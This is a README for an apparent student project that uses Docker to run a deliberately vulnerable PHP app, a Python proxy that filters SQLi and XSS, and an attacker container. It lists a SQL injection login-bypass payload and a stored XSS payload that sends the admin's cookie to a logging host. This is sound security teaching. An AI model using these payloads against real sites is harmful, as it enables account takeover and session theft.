# QuickNotes - Vulnerability demonstration & mitigation via Docker

This project demonstrates how to secure a very simple vulnerable web application using an HTTP proxy. The implementation includes a vulnerable service, a proxy-based protection mechanism, and an attacker node, all orchestrated via Docker.

## Architecture

The project includes three Docker containers:

- **vuln_web**: A PHP-based web application with known vulnerabilities.
- **proxy**: A Python-based HTTP proxy that filters and blocks SQLi and XSS attacks.
- **attacker**: An interactive node used to exploit vulnerabilities and demonstrate attacks.

## Vulnerabilities demonstrated

- **SQL Injection**: Bypass login using payloads like:
     - `a' OR '1'='1`
     - TODO add others
- **Stored XSS**: Malicious scripts can be submitted via the bug report and executed when viewed by the admin, like:
     -  <script>fetch('http://localhost:8000/log?cookie='+document.cookie);</script>
     - TODO add others

## Features

- Dynamic runtime enabling/disabling of filters (via `/config` endpoint)
- Interactive attack simulation 

## Setup

### Requirements

- Docker
- Docker Compose
- `make` for convenience

### Build and run

Start the application (proxy + web app):

```sh
make up
```

Launch the attacker interactively:

```sh
make interactive-attack
```

Stop all services and clean up:

```sh
make down
```

## Makefile commands

| Command                | Description                                      |
|------------------------|--------------------------------------------------|
| `make up`              | Builds and starts `vuln_web` and `proxy`         |
| `make interactive-attack` | Starts the `attacker` container with a CLI    |
| `make down`            | Stops all services and removes volumes           |
| `make logs`            | Displays logs from all containers                |
| `make restart`         | Clean restart of all containers                  |
| `make enable-filters`  | Enables SQLi and XSS filters at runtime          |
| `make disable-filters` | Disables SQLi and XSS filters                    |
| `make check-config`    | Checks the current filter status from proxy      |


## Accessing the app

- Web application (via proxy): [http://localhost:8888]
- Admin interface (view bug reports): `admin.php` within the app

## Author

- Student: Scarzella Anna
- Professor: https://github.com/auino
